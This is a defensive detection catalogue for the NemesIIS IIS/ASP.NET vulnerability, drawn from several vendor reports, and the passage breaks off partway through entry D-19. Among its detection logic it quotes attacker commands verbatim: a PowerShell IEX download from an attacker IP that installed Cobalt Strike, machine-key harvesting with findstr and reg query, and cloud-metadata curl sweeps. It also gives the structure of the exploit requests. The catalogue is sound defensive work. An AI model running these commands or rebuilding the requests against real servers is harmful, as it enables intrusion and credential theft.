# Detections

Each entry has an Origin: `vendor-published rule` (rule text from a vendor), `vendor-described logic` (a vendor describes the behavior but publishes no rule) or `derived by bot (untested)` (written by an agent from reported behavior, never run against real data).

Fidelity is `high`, `medium` or `low` as vendor-validated, `untested (vendor says)` when the vendor says it is not yet validated, `not stated` when the vendor gives no validation, or `untested` for derived logic.

Vendor rule text is copied only when its license clearly allows it. Otherwise it is linked and summarized.

## IIS / web logs

### D-01: NemesIIS exploit request in IIS or proxy logs

- **Origin:** vendor-described logic
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (original publication, Request-layer detection, IOC table; relays SANS ISC on the `X-Cmd` variant in Update #7); [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (exploit chain and web-log hunting guidance; Sorry chain; honeypot observations in the 2026-12-13 update); [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader) (Anatomy of a request, the 57 pages, Hunt in IIS logs and Indicators: 13 runs of the Sorry loader kit on its sensors); [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) (Update 7 IIS-log details of two exploit sources on one server; Q&A "What do exploitation attempts look like in web logs?"); [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/) (Indicators of compromise: source IPs and user agents)
- **Rule text:** none published; Huntress gives regexes in its IOC table and Lupovis and Field Effect list log patterns, summarized here.
- **Log source, fields and prerequisites:** IIS W3C logs (or reverse proxy / WAF logs) with `cs-uri-stem`, `cs-uri-query`, `cs(User-Agent)`, `sc-status` and `time-taken`. Logging a custom request header such as `X-Cmd`, the `Accept` header or the payload-URL header needs an IIS custom logging field (Lupovis: enhanced logging or a reverse proxy). Decode the URL repeatedly (percent and Unicode encoding) before matching. Field Effect adds HTTPERR logs, and reverse proxy or WAF logs that record response headers for the `X-Marker` probe.
- **Logic:** Huntress describes the published exploit as a set of pieces to match together, not alone:
  - the logged path starts with `/:`, a right double quotation mark (U+201D) and `,1)` in every exploit request Huntress analyzed; Huntress also lists an ASP.NET cookieless-path token such as `/(X(A))/`;
  - Unicode quotation marks (U+201C or U+201D) and the U+2028 line separator;
  - the Visual Basic initializer `Shared+Sub+New` followed later by `HttpContext.Current.Response` (IIS logs spaces as `+`), and the wrapper tail `Sub+R(__ctrl)`, `#Const+P=1`, `#EndIf`;
  - 7 or 8 `/.../` segments, then `Windows/WinSxS/<folder containing aspnet_webadmin_b03f5f7f11d50a3a>/default.aspx`; the folder suffix changes with the OS build, so match only the constant parts;
  - backslash traversal in the query string, a literal question mark inside the logged path, or a query string such as `x`;
  - several requests within one second with the same payload and different WinSxS folder names, typically 404 then 200;
  - GET paths naming an `o_` file of six lowercase letters or digits plus `.txt` (the loader's read-back), payload requests with no User-Agent, and padding-only paths of 250 to 298 characters.
  - Unit 42 describes the same request pieces: a URL longer than 259 characters padded with multi-dot `/.../` segments, a cookieless session token `/(X(...))/` paired with a `..?` sequence, and encoded Unicode quotation marks and line separators aimed at WinSxS paths; the Sorry operator used `/(X(A))/` ([C-01](clusters/C-01-sorry-loader-kit.md)).
  - In the Sorry attack Unit 42 saw the injected code read its payload URL from a custom request header whose name changes every run (`X-ATOUXL`, `X-BEEWOS`, `X-XPRKPD`, `X-JBWHIR`: `X-` and six capital letters in all four, our observation), and exploit variants that take commands from a custom request header. Unit 42 says not to rely on the header name.
  - Lupovis describes the kit that delivers Sorry ([C-01](clusters/C-01-sorry-loader-kit.md)) from 13 runs on its sensors. Every run is exactly 57 requests of one template, the injected VB identical apart from letter case and header name. The requests go to 57 WinSxS pages in the same order:
    - `default.aspx` in `netfx4-aspnet_webadmin`: 49 requests (x86, amd64 and arm64; versions 4.0.9232.17020 to 4.0.15920.100);
    - `default.aspx` in `netfx-aspnet_webadmin`: 5 requests (6.3.9600.16384, 10.0.14393.0, 10.0.19041.1);
    - the RD Web Access pages `tsportalwebpart` `Default.aspx` and `tsportalwebfeed` `WebFeed.aspx`: 3 requests (Windows Server 2016 and 2019 builds).

    Lupovis's IIS-log patterns are worth a look one at a time, and together they are this kit:
    - `cs-uri-stem` containing `/(X(`, `%E2%80%A8`, `/Windows/WinSxS/`, one of the four component names, or `Assembly.Load` (letter case is randomised);
    - `cs-uri-query` of backslash walks (`\..\..\..`) ending `?x`;
    - if logged, a `cs(Accept)` of exactly three letters or digits followed by `/*` (Lupovis's example `8Nz/*`);
    - with enhanced logging or a proxy, a request header whose value is a bare `http://` URL ending `/data.js` or `/hello.png`, and unfamiliar header names of `X-` plus one capital and five lowercase letters (Lupovis's runs show names such as `X-Ejqtgq`).

    Each run also rotates eight late-2023 browser user agents (Chrome 118 and 120 on Windows, macOS and Linux, Edge 120, Firefox 121 on Windows and Linux, Safari 17.1 on macOS); Lupovis says the `Accept` header and the user agents both make good detections. Since 2026-12-12T19:59Z every run starts with a plain `GET /` a fraction of a second before the first exploit request.
  - Interim mitigation (Lupovis): block request paths containing `/(X(` together with `%E2%80%A8` or `WinSxS` at the reverse proxy or WAF, and do not rely on the header name.
  - Field Effect lists the same pieces (paths beginning `/:`, U+201D and `,1)`; paths longer than 259 characters with repeated padding; repeated `...` segments; requests involving WinSxS, `aspnet_webadmin` or `default.aspx`) and adds:
    - the encoded paragraph separator `%E2%80%A9` beside `%E2%80%9C`, `%E2%80%9D` and `%E2%80%A8`;
    - the strings `#If+P=0`, `Shared+Sub+New`, `Sub+R(__ctrl)` and `#Const+P=1`, which both exploit sources on one server (23.166.88[.]6 and 38.114.120[.]119, about 50 minutes apart on 2026-12-09) sent with only the injected payload differing, and with the same Firefox 137 user agent, which legitimate browsers also send;
    - bursts from one source with the same payload and different WinSxS folder names: treat a burst as one attempt, expect 404s, and check whether any request returned 200 or 500. The request that ran its payload returned 200 after two to three seconds while ASP.NET compiled the page, with the 404s within two seconds before it; the same request repeated over HTTPS returned 500 in 133 milliseconds, because the injected constructor runs once per application;
    - an `X-Marker` response header with a random value, added by an in-process probe that starts no child process; visible only in logs that record response headers;
    - POST requests to a recently created `.ashx` or `.aspx` file that return 404: the `default_jsbg.ashx` web shell answers every request with a fake IIS 404 page, including those that run commands ([D-18](#d-18-web-shell-written-into-the-web-root-by-the-iis-worker)).
  - Rapid7 lists 20 "threat actor source IP addresses" (exploit sources, our reading) and four self-named user agents (`Nemesiis-cve-2026-142748-weaponized`, `NemesIIS-PoC`, `NemesIIS-Killworld-Go/1.0`, `NemesIIS-Key-Go/1.0`) without saying which requests carried them. A `cs(User-Agent)` containing `nemesiis` in any letter case also catches Lupovis's checker `nemesiis-cve-2026-142748-c/1.0` (our note, untested; expected false positives are security scanners and researchers that name their checks after the vulnerability, which still show who is probing).

  For higher fidelity Huntress requires both sides of the request: the compiler-breakout characters (a typographic quote followed by U+2028) and legacy path traversal toward an ASP.NET page. Huntress relays SANS ISC reporting of the same template running commands taken from an `X-Cmd` request header. Do not rely on status codes or response time: in one log 66 of 128 exploit requests returned 500 and 47 returned 200, and a 404 or 400 on a crafted path does not show that a server is patched.
- **Fidelity:** not stated; Lupovis describes no validation of its patterns. Huntress says a request-layer hit shows an attempt, not success, and should be correlated with host telemetry ([D-10](#d-10-iis-worker-reads-the-winsxs-carrier-event-4663), [D-02](#d-02-iis-worker-starts-compiler-pairs-exploit-checks-and-discovery-commands)).
- **Known false positives:** none reported; Huntress's honeypot shows vulnerability scanners sending the same template (their checks make the server reply only with `NEMESIIS-RCE`, a per-scan token and the server name).
- **Gaps and evasions:** Huntress says an attacker can change the cookieless token, response marker, nonce, User-Agent and WinSxS build. Huntress's description of the path start names U+201D, but the literal in its IOC table renders as an ASCII double quote in both verbatim copies we hold: match the encoded and decoded U+201C/U+201D and the ASCII quote. Custom headers such as `X-Cmd` vary in case and are absent from default IIS logs. Unit 42 says exploitation succeeds even when IIS logs an HTTP 500. Unit 42 saw a distributed version brute-force: 19 addresses in one /24 range each sent one or two requests guessing a different .NET Framework build, staying below per-address thresholds, so aggregate by network range as well as by address. Attackers that lock out competitors make probes fail without patching (Unit 42: WinSxS carrier pages renamed so requests return 404, and a persistence DLL that answers exploit-pattern requests lacking its secret header with an empty HTTP 200), so a server that stops responding to NemesIIS probes is not necessarily patched. The Sorry loader kit uses different names in its injected VB (Lupovis's decoded request): `HttpContext.Current.Request` (it reads a header), `#If n=0`, `Sub P(__ctrl)`, `#Const n=1` and `#End If`. Huntress lists `HttpContext.Current.Response`, `Sub R(__ctrl)`, `#Const P=1` and `#EndIf`, so a literal match on Huntress's wrapper pieces misses this kit. Match the structure instead: `Shared Sub New`, a `#If` / `#Const` guard and a `(__ctrl)` method (our note, untested; legitimate requests rarely carry VB source, so the expected false positives are few, though other NemesIIS exploit builds would match too). The kit also uses RD Web Access carrier pages, not only `aspnet_webadmin`. Payload-URL header names appear in two letter cases: all capitals from Unit 42 (`X-ATOUXL`) and one capital plus lowercase from Lupovis (`X-Ejqtgq`). Lupovis's regex `^X-[A-Z][a-z]{5}$` misses the first form if applied case-sensitively; HTTP header names are case-insensitive, so match `X-` plus six letters in any case (our note, untested; legitimate application headers of that shape are the false-positive driver, so require a URL as the header value). Lupovis names the user agents by browser and version only, without the full strings. Field Effect says IIS logs can replace Unicode characters with `?`, record spaces as `+` and drop cookieless segments such as `/(X(A))/`: search the encoded, decoded and substituted forms, and use HTTPERR, reverse proxy and WAF logs for the original request. One Field Effect payload split its `NEMESIIS-RCE` marker so the full string appears only in command output, not in the request. Field Effect advises matching on request patterns rather than source addresses, which change between operators.
- **Clusters:** none for the public exploit template, which many unattributed sources use; the Sorry loader kit's fingerprint (the 57-page sequence, `Accept` header, user-agent set and payload-URL header) is [C-01](clusters/C-01-sorry-loader-kit.md)'s
- **CVE:** CVE-2026-142748

## Process (EDR / Sysmon)

### D-02: IIS worker starts compiler pairs, exploit checks and discovery commands

- **Origin:** vendor-described logic (Huntress, Unit 42); vendor-published rule for the `w3wp.exe` children (Lupovis KQL)
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (original publication; Updates #2 and #7 context; Post-exploitation behavior; IOC table); [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (endpoint hunting guidance; Sorry chain; machine-key command, Figures 3 and 4, image-read; chunked payload delivery, Figure 5, image-read); [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader) (Hunt on the host: KQL query for `w3wp.exe` children); [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) (Variants A, B and F; Post-compromise activity; Detection guidance; Q&A "What indicates successful exploitation on the server?"; relays Sophos on markers); [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/) (Rapid7 observed exploitation: enumeration checks and the Cobalt Strike PowerShell download)
- **Rule text:** none published by Huntress, Unit 42, Field Effect or Rapid7. Lupovis's KQL query is not copied: the page states no license ("All rights reserved"). Use the link above.
- **Log source, fields and prerequisites:** process creation with full command line and parent image (Sysmon Event 1, or Security Event 4688 with command-line auditing enabled); Lupovis's query runs on Microsoft Defender for Endpoint `DeviceProcessEvents`.
- **Logic:** with `w3wp.exe` as parent or ancestor, alert on:
  - `vbc.exe` started in pairs (Huntress saw 182 `vbc.exe` processes for 91 compile events);
  - `cmd.exe` redirecting output to `C:\Windows\TEMP\o_<six letters or digits>.txt` (the two-request loader), or a bare `cmd /c echo NEMESIIS-RCE:... & whoami`, with `whoami.exe`, `ipconfig.exe`, `tasklist.exe`, `NETSTAT.EXE`, `net.exe` or `ROUTE.EXE` beneath it;
  - `whoami.exe` or `HOSTNAME.EXE` as a direct child of `w3wp.exe`;
  - arithmetic canaries: `set /a` on an 8-digit number minus 1 (for example `set /a 12345678-1`), `set /a` on two 4-digit numbers added (for example `set /a 1234+5678`) with output redirected to a randomly named `.txt` in a `Windows\Temp` directory, `echo RCE:&set /a`, and `whoami > C:\Windows\Temp\KB<digits>.tmp`;
  - the strings `NEMESIIS`, `__NEM_`, `NEMESIIS-RCE`, `NEMESIIS-CMD-BEGIN` or `NEMESIIS-CMD-END` anywhere in the `w3wp.exe` process tree (Huntress calls the first two AI pentesting framework indicators);
  - other unexpected children: PowerShell, `cmd.exe`, script hosts and living-off-the-land tools (for example `certutil.exe` fetching GodPotato); Unit 42 likewise advises watching `w3wp.exe` for unexpected `vbc.exe` invocations, child shells and anomalous file writes;
  - `MSBuild.exe` started by `w3wp.exe`: Unit 42 calls this pair a high-fidelity sign of compromise with no legitimate use on an IIS or Exchange server (the Sorry loader, [D-04](#d-04-device-health-scheduled-task-runs-msbuild-as-system-then-stops-databases-sorry-loader)). Lupovis's KQL returns `MSBuild.exe`, `cmd.exe` or `powershell.exe` started by `w3wp.exe`, with time, device, command line and account. Lupovis says `vbc.exe` from `w3wp.exe` is normal when a page compiles for the first time, and `MSBuild.exe` from `w3wp.exe` is not;
  - Base64 chunks appended to files under `%TEMP%` with `echo|set /p=` after a blocked `certutil` download (Unit 42, Figure 5, image-read); Unit 42's machine-key command (Figure 3, image-read) also echoes `NEMESIIS` plus random characters between its commands and redirects output to a `.txt` file in `C:\Windows\TEMP`.
  - Field Effect's check formats from victim telemetry: Variant A `cmd /c whoami&echo RCE:&set /a <digits>-1` (more than a dozen unrelated organisations within three hours on 2026-12-09); Variant B `cmd.exe /c echo HG<8hex> && whoami`; Variant F `cmd /c echo NEMESIIS-RCE:<id>-%USERNAME%&whoami`, `cmd /c echo NMT<digits>-<digits>-<digit> & whoami & hostname & ver`, `echo M<digits> & whoami & hostname & ver`, the `ENDNMSS` check that writes to `%TEMP%\o` and `%TEMP%\e` ([C-08](clusters/C-08-endnmss-webshell-toolset.md)), `set /a <digits>+<digits>` into `C:\Windows\TEMP\o_<6alnum>.txt`, `whoami` into `c:\windows\temp\KB<digits>.tmp`, and `powershell -nop -c (pwd).Path`;
  - Rapid7's checks at all impacted customers: `cmd /c whoami&echo RCE:&set /a <8 digits>-1` (Field Effect's Variant A) and `cmd /c echo NEMESIIS-RCE:<token>-<HOST>$&whoami`, where the host name and `$` appear in place of Field Effect's `%USERNAME%`; and, in some environments, PowerShell `(IEX ((new-object net.webclient).downloadstring('hxxp://38.33.137[.]165:30858/Wmdrb'))`, which installed a Cobalt Strike beacon ([C-09](clusters/C-09-cobalt-strike-swagger-beacon.md), [D-23](#d-23-cobalt-strike-beacon-with-swagger-uris-to-38331371165)). Rapid7 names three InsightIDR rules that alerted on this activity ([D-22](#d-22-rapid7-product-coverage-named-by-rapid7));
  - Field Effect also advises: `w3wp.exe` starting `cmd.exe`, `powershell.exe` or `pwsh.exe`, including `-EncodedCommand`, `iex` or `irm`; discovery tools started directly (`whoami.exe`, `hostname.exe`, `systeminfo.exe`, `ipconfig.exe`, `tasklist.exe`, `netstat.exe`); `net.exe` or `net1.exe` with `/domain`, and `whoami /groups` filtered for Domain Admins, which typically precede lateral movement; `certutil.exe` with `-decode` or `-urlcache`, and `findstr.exe`, `curl.exe` or `reg.exe` beneath `w3wp.exe`; `curl.exe` to 169.254.169[.]254 or metadata[.]google[.]internal (a cloud-credential sweep that also requests an IMDSv2 token whatever the hosting); `netsh wlan show profiles` beneath `w3wp.exe`; repeated commands with `set /p=` followed by Base64 text (one fragment begins `TVqQ`, an executable header); decoded PowerShell using `Net.WebClient` `DownloadString` with `IEX`;
  - marker strings in command lines or output, matched case-insensitively on their fixed parts: `NEMESIIS`, `NEMESIIS-RCE:`, `NEMESIIS-END` and `nemesiis-end` ([C-07](clusters/C-07-nemesiis-end-toolset.md)), `ENDNMSS` ([C-08](clusters/C-08-endnmss-webshell-toolset.md)), `NMT` plus digits, `@@` markers ending `:B@@` or `:E@@` (the configuration harvest), section labels with two tildes on each side such as `~~DA~~` and `~~END~~` (Active Directory discovery), and, credited by Field Effect to Sophos, `NEMESIIS-CMD-BEGIN`, `NEMESIIS-CMD-END` and `__NEMESIIS_DONE__`;
  - the output files these commands leave: `C:\Windows\TEMP\o_*.txt` and, credited to Sophos, `nmx_<8hex>.txt`, also in the NetworkService profile's temporary directory, user profile folders or `C:\inetpub`; files named `o`, `e` and `s.b64` in the application pool identity's temporary directory.
- **Fidelity:** not stated. Unit 42 calls `w3wp.exe` → `MSBuild.exe` a "high-fidelity" sign of compromise; that is Unit 42's judgement of the pair, not a validation result. Lupovis and Field Effect describe no validation of their logic.
- **Known false positives:** normal ASP.NET dynamic compilation also starts `vbc.exe` from `w3wp.exe`; Huntress says compilation alone is normal or low-confidence activity. Web applications that legitimately shell out to `cmd.exe`. Field Effect: legitimate ASP.NET applications can invoke `vbc.exe`, so compiler activity alone does not establish exploitation; `powershell -nop -c (pwd).Path` and `netsh wlan show profiles` are legitimate on their own.
- **Gaps and evasions:** the public marker-only PoC runs entirely inside `w3wp.exe` and starts no child process, and in-memory loaders such as `m15.dll` ([C-03](clusters/C-03-m15-machinekey-stealer.md)) need none; Huntress says the absence of a child process does not rule out exploitation. Unit 42's five reflective loader variants and the "YK" miner tooling also run inside `w3wp.exe` memory with `Assembly.Load`. Markers, file names and arithmetic are attacker-chosen. Field Effect saw an in-process probe that only adds an `X-Marker` response header ([D-01](#d-01-nemesiis-exploit-request-in-iis-or-proxy-logs)), and relays Lupovis on a Notepad++ side-loading backdoor launched through WMI, so it is not a child of `w3wp.exe` ([D-19](#d-19-security-tool-disabling-and-persistence-from-the-iis-worker)). A marker split in the request appears whole only in the output.
- **Clusters:** none for the generic checks; the `NEMESIIS-END` wrapper is [C-07](clusters/C-07-nemesiis-end-toolset.md), the `ENDNMSS` marker [C-08](clusters/C-08-endnmss-webshell-toolset.md) and the `Wmdrb` download [C-09](clusters/C-09-cobalt-strike-swagger-beacon.md)
- **CVE:** CVE-2026-142748

### D-03: ASP.NET machine-key discovery from the IIS worker (process creation)

- **Origin:** vendor-published rule
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Update #5 and Detection Guidance: Update 12/10); rule `proc_creation_win_iis_machine_key_discovery.yml` in [gist 9ac8b024, revision 7209603e](https://gist.githubusercontent.com/4ndr3w6/9ac8b0249887553f91ec4e781089bb69/raw/7209603e3d7d4d8ed289f6345344e79670f1c3d2/proc_creation_win_iis_machine_key_discovery.yml) by Andrew Schwartz (Huntress); upstream contribution [SigmaHQ PR #6750](https://github.com/SigmaHQ/sigma/pull/6750) (open, not merged, on 2026-12-13); [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (Attempted MachineKey Retrieval: the same searches observed in multiple attacks, Figures 3 and 4, image-read); [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) (Configuration and credential harvesting: the same command in text, from victim telemetry); [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/) (Rapid7 observed exploitation: one literal run of the command, from telemetry of impacted customers)
- **Rule text:** not copied: the gist states no license. Use the link above.
- **Log source, fields and prerequisites:** process creation with `ParentImage`, `Image`, `OriginalFileName` and `CommandLine` (Sysmon Event 1; Security 4688 lacks `OriginalFileName`).
- **Logic:** parent ends in `\w3wp.exe` and the child is one of: `reg.exe` (or `cmd.exe` running `reg`) with `Microsoft\ASP.NET` in the command line; `find.exe` or `findstr.exe` (or `cmd.exe` running them) with `machineKey`, `validationKey` or `decryptionKey`; `appcmd.exe` listing the `machineKey` config section; `aspnet_regiis.exe` with `-pd` or `-pdf` on `system.web/machineKey`; PowerShell or pwsh with `AutoGenKey`, `decryptionKey`, `machineKey`, `Microsoft\ASP.NET` or `validationKey`. The `findstr` web-root search Huntress saw in Update #1 (`connectionString ... machineKey EncryptionKey DecryptionKey ...`) falls inside this logic, as does the command Unit 42 saw in multiple attacks: `w3wp.exe` → `cmd.exe` running `findstr` searches for `machineKey` in the 64-bit and 32-bit .NET Framework `Config` folders and a `reg query` of the ASP.NET `AutoGenKeys` key (Figures 3 and 4, image-read). Field Effect gives the command in text: `cmd.exe /c (echo NEMESIIS<id>00&findstr /s /i /c:"machineKey" ...Framework64\v4.0.30319\Config\*.config"&echo NEMESIIS<id>01&...Framework\...&echo NEMESIIS<id>02&whoami /user&echo NEMESIIS<id>03&reg query "HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys" /s) > C:\Windows\TEMP\o_<random>.txt`, which this logic matches. Rapid7 gives one literal run: `C:\Windows\System32\cmd.exe /c (echo NEMESIIStzfn900&findstr /s /i /c:machineKey C:\WINDOWS\Microsoft.NET\Framework64\v4.0.30319\Config\*.config&...&reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s) > C:\WINDOWS\TEMP\o_yvsho6.txt 2>&1`, with unquoted arguments, a full `cmd.exe` path and `2>&1`, which this logic matches. The output file was retrieved (Rapid7 does not say by whom) and held the account SID and the full `AutoGenKeyV4` machine key, and says the actors target machine keys to keep access after a patch. Field Effect advises rotating machine keys, including auto-generated keys, on any server showing these searches without waiting for confirmation of theft. Huntress's own confidence rating (not a validation): this process detection alone high, the registry rule [D-12](#d-12-aspnet-auto-generated-machine-key-registry-access-event-4663) alone medium, both from the same process ID critical.
- **Fidelity:** not stated: Huntress describes no validation of this rule against data.
- **Known false positives:** per the rule, legitimate IIS application functionality or authorized testing that runs administrative tooling from `w3wp.exe`, and a search of the Windows cryptographic key store from `w3wp.exe`.
- **Gaps and evasions:** Huntress says the Windows key-store folders `Crypto\RSA\MachineKeys` and `Crypto\DSS\MachineKeys` are excluded from this analytic, but the rule's `machineKey` substring also matches those paths (Sigma `contains` ignores case), which the rule lists as a false positive instead. Code running inside `w3wp.exe` (the NemesIIS payload itself, or `m15.dll`) can read keys through .NET without starting a process. Huntress says machine-key discovery alone should not be attributed to NemesIIS; the preceding request, carrier read, compiler activity or `NEMESIIS` markers provide that.
- **Clusters:** none (the machine-key searches in Update #5 and Rapid7's run are unclustered; the in-memory [C-03](clusters/C-03-m15-machinekey-stealer.md) stealer is not matched, see gaps)
- **CVE:** CVE-2026-142748

### D-04: Device Health scheduled task runs MSBuild as SYSTEM, then stops databases (Sorry loader)

- **Origin:** vendor-described logic
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Update #8 and IOC table); [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (Sorry ransomware delivered through NemesIIS, Figure 1 (image-read), IOC table); [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader) (relays r3nzsec's Exchange case: Host (public case) indicators)
- **Rule text:** none published; Huntress gives regexes in its IOC table, summarized here.
- **Log source, fields and prerequisites:** process creation with command line, user and parent (Sysmon Event 1 or Security 4688 with command lines). Task registration is also visible in Security Event 4698 (needs Audit Other Object Access Events) and the TaskScheduler Operational log.
- **Logic:** the sequence Huntress saw across multiple incidents:
  1. `schtasks.exe /Create /XML` importing `C:\ProgramData\DeviceHealth_<10hex>\task.xml`, registering `\Microsoft\Windows\DeviceHealth\D<10hex>` (regex `\Microsoft\Windows\DeviceHealth\D[0-9a-f]{10}`);
  2. 64-bit `MSBuild.exe` running as SYSTEM with `/nologo /v:q /nr:false /m:1` and `C:\ProgramData\DeviceHealth_<10hex>\project.xml` as its only argument;
  3. `csc.exe` reading a command file from a randomly named folder under `C:\Windows\TEMP`, then `cvtres.exe` (C# compilation by the inline task);
  4. `schtasks.exe /Delete /TN \Microsoft\Windows\DeviceHealth\D<10hex> /F`;
  5. SYSTEM running `net stop MSSQLSERVER` and `wmic.exe service where "name like 'mssql%'" call stopservice` (and the same for `mysql%`), plus a check of whether the server is domain-joined, before files are renamed to `.sorry`.

  Unit 42's variant on an Exchange server, where application pools run as LocalSystem: the loader inside `w3wp.exe` starts `MSBuild.exe` itself with the project file `C:\ProgramData\DeviceHealth_<10hex>\project.xml` (text and IOC table; Figure 1, image-read, shows `w3wp.exe` → `MSBuild.exe`), the encryptor deletes the `\Microsoft\Windows\DeviceHealth\D<any>` task (vendor `D<ID>`) before encrypting, and SQL Server and MySQL are stopped. Unit 42 calls `w3wp.exe` → `MSBuild.exe` a high-fidelity sign of compromise with no legitimate use on an IIS or Exchange server. Match both parents of `MSBuild.exe`: the Task Scheduler (Huntress) and `w3wp.exe` (Unit 42).

  Lupovis relays r3nzsec's Exchange case. Two `MSBuild.exe` processes ran as SYSTEM as children of `w3wp.exe`, each with a `C:\ProgramData\DeviceHealth_*\project.xml` project and `FileEncryptor20` loaded. They were followed by `net stop MSSQLSERVER`, MySQL stopped through `wmic`, and scheduled tasks deleted before encryption. That case is very likely Unit 42's own intrusion (`SAME-EVENT?`, see [C-01](clusters/C-01-sorry-loader-kit.md)). So it shows that more than one MSBuild process can run, but it is not an independent third variant.
- **Fidelity:** not stated. Unit 42 calls `w3wp.exe` → `MSBuild.exe` a "high-fidelity" sign of compromise; that is Unit 42's judgement of the pair, not a validation result.
- **Known false positives:** MSBuild on build servers and developer machines (not normally as SYSTEM with a project under `C:\ProgramData\DeviceHealth_`); database maintenance that stops SQL services.
- **Gaps and evasions:** the folder, task names and MSBuild switches are attacker-chosen; the MSBuild inline-task technique itself is generic. Huntress notes the loader swallows errors, so a failed step can leave artifacts behind (useful for hunting). Unit 42 says the chain runs in memory inside trusted binaries, so detections based on files alone may miss it.
- **Clusters:** [C-01](clusters/C-01-sorry-loader-kit.md)
- **CVE:** CVE-2026-142748

### D-05: Encoded PowerShell launches an embedded Python from EdgeComponentStaging (EtherHiding backdoor)

- **Origin:** vendor-described logic
- **Sources:** [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) (Update #4 and IOC table)
- **Rule text:** none published.
- **Log source, fields and prerequisites:** process creation with command line (Sysmon Event 1 or 4688), PowerShell Script Block Logging (Event 4104) to see `IEX`, and file creation (Sysmon Event 11) for the Startup folder; scheduled-task registration (4698 or TaskScheduler Operational).
- **Logic:** encoded PowerShell using `IEX` that starts a Python 3.11.7 interpreter from `%TEMP%\EdgeComponentStaging\`, which runs a randomly named script through `pythonw`; persistence through `%Startup%\MicrosoftEdgeUpdate.cmd`, a randomly named `<8hex>_svc.cmd` file and a scheduled task named `MicrosoftEdgeUpdateTask<4hex>`.
- **Fidelity:** not stated.
- **Known false positives:** legitimate Microsoft Edge update tasks also start with `MicrosoftEdgeUpdateTask` (our note). Requiring exactly four hex characters after that prefix narrows the match (our note, untested); a legitimate task that happens to be named that way remains the false-positive driver.
- **Gaps and evasions:** Huntress publishes no script hash, smart-contract address or C2, so the backdoor's network side cannot be matched; folder and file names can change.
- **Clusters:** [C-02](clusters/C-02-etherhiding-python-backdoor.md)
- **CVE:** CVE-2026-142748

### D-14: NemesIIS exploitation in Cortex XDR .NET telemetry from the IIS worker (XQL hunt)

- **Origin:** vendor-published rule
- **Sources:** [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/) (Unit 42 Managed Threat Hunting Queries, in every version since the original publication)
- **Rule text:** not copied: the page states no license for the query. Use the link above.
- **Log source, fields and prerequisites:** Cortex XDR `xdr_data`: .NET runtime events (`ENUM.DOT_NET`) from `w3wp.exe` with their `dynamic_event_string_map` (stack trace, request URI, source IP, physical path, COM object), and process-start events for children of `w3wp.exe`. Needs the Cortex XDR agent; not portable as written to other products.
- **Logic:** pre-filters .NET events from `w3wp.exe` for WinSxS paths, path segments of three or more dots, the control characters the smuggled quotes become, VB directives and keywords (`#If`, `#Const`, `Shared Sub New`, `HttpContext.Current`, `CreateObject`, `WScript.Shell`), a request URI of the form `/?.?` or `/?..?`, and the .NET exception text about `..` leaving the top directory. It scores ten flags (WinSxS, triple dot, a second colon in the physical path, mangled quote, mangled line separator, VB payload, a static constructor running in a WinSxS-compiled assembly, stale query URI, shell COM objects, the exception) and keeps events with a WinSxS, static-constructor or mangled-line-separator hit, or a score of at least 2. It extracts the injected code, nonce, WinSxS component, traversal depth and the request parameter that carried a command, classifies the payload (command execution through `WScript.Shell`, header probe, other injected code), and joins `cmd.exe`, `powershell.exe` or `pwsh.exe` started by the same worker from 2 seconds before to 60 seconds after the .NET event. A static-constructor hit is labelled "YES (static ctor ran)", Unit 42's marker that the injected code executed.
- **Fidelity:** not stated: Unit 42 says its Managed Threat Hunting team uses the query and calls the flags "grounded in observed telemetry", but describes no validation result.
- **Known false positives:** none reported.
- **Gaps and evasions:** Cortex XDR only. Payloads that avoid VB keywords and WinSxS carriers score lower. The child join covers only `cmd.exe`, `powershell.exe` and `pwsh.exe`, so in-memory chains that start other children, such as `w3wp.exe` → `MSBuild.exe` in the Sorry loader ([D-04](#d-04-device-health-scheduled-task-runs-msbuild-as-system-then-stops-databases-sorry-loader)), or none (reflective loaders), show no command.
- **Clusters:** none
- **CVE:** CVE-2026-142748

### D-19: Security-tool disabling and persistence from the IIS worker

- **Origin:** vendor-described logic
- **Sources:** [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748) (Variant E, Update 5 and payload analysis in Update 6; Q&A "What indicates successful exploitation on the server?"; relays [Lupovis](https://www.lupovis.io/blog/nemesiis-operator-open-server-notepad-backdoor) on a Notepad++ side-loading backdoor, not processed here)
- **Rule text:** none published.
- **Log source, fields and prerequisites:** process creation with parent and command line (Sysmon Event 1 or Security 4688 with command-line auditing); registry value writes (Sysmon Event 13); file creation (Sysmon Event 11); scheduled-task creation (Security 4698, needs Audit Other Object Access Events, our note); image loads (Sysmon Event 7) for the side-loaded DLL (our note).
- **Logic:** Field Effect advises looking for `w3wp.exe` descendants that:
